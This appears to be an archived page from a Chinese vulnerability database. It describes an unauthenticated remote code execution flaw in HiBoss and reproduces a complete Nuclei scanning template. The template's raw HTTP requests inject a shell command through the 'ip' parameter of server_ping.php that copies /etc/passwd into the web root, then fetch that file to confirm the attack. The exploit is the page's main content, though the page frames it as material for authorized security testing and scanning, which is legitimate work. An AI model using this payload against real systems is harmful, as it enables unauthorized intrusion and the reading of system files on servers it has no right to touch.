---
title: 'hiboss-rce: Hiboss - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: hiboss
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/hiboss-rce.yaml
biupoc_url: https://poc.biu.life/ti/iXsi6gRJcWuF0Ehp9-Uhl3SxiPEqOvkYu97-dS9alHHu0tg24sKeQ7vJekUYoyHEPj9kBQ4NL7XQzx5XlBE
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/hiboss-rce.yaml
- https://s4e.io/tools/hiboss-remote-code-execution
- https://github.com/SleepingBag945/dddd/releases
---

# hiboss-rce: Hiboss - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/iXsi6gRJcWuF0Ehp9-Uhl3SxiPEqOvkYu97-dS9alHHu0tg24sKeQ7vJekUYoyHEPj9kBQ4NL7XQzx5XlBE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：hiboss
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

HiBoss allows remote unauthenticated attackers to cause the server to execute arbitrary code via the 'server_ping.php' endpoint and the 'ip' parameter.

## PoC

```yaml
id: hiboss-rce

info:
  name: Hiboss - Remote Code Execution
  author: pikpikcu
  severity: critical
  description: HiBoss allows remote unauthenticated attackers to cause the server to execute arbitrary code via the 'server_ping.php' endpoint and the 'ip' parameter.
  reference:
    - http://wiki.xypbk.com/Web%E5%AE%89%E5%85%A8/%E5%AE%89%E7%BE%8E%E6%95%B0%E5%AD%97/%E5%AE%89%E7%BE%8E%E6%95%B0%E5%AD%97%20%E9%85%92%E5%BA%97%E5%AE%BD%E5%B8%A6%E8%BF%90%E8%90%A5%E7%B3%BB%E7%BB%9F%20server_ping.php%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md?btwaf=40088994
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-77
  metadata:
    max-request: 2
  tags: hiboss,rce,intrusive,vuln

http:
  - raw:
      - |
        GET /manager/radius/server_ping.php?ip=127.0.0.1|cat%20/etc/passwd>../../{{randstr}}.txt&id=1 HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded; charset=UTF-8
      - |
        GET /{{randstr}}.txt HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:.*:0:0:"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100c839e744ff1c23ec4fc76573e5a1408712625dc2739173d538a06a170055bac9022029ac2ebb88f935f0131195b988e2d5216e492f2d5c5664a9a47e544a2dcc2c26:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_hiboss-rce-hiboss-remote-code-execution.yaml`](../../pocs/2025/2025_hiboss-rce-hiboss-remote-code-execution.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/hiboss-rce.yaml
- https://s4e.io/tools/hiboss-remote-code-execution
- https://github.com/SleepingBag945/dddd/releases
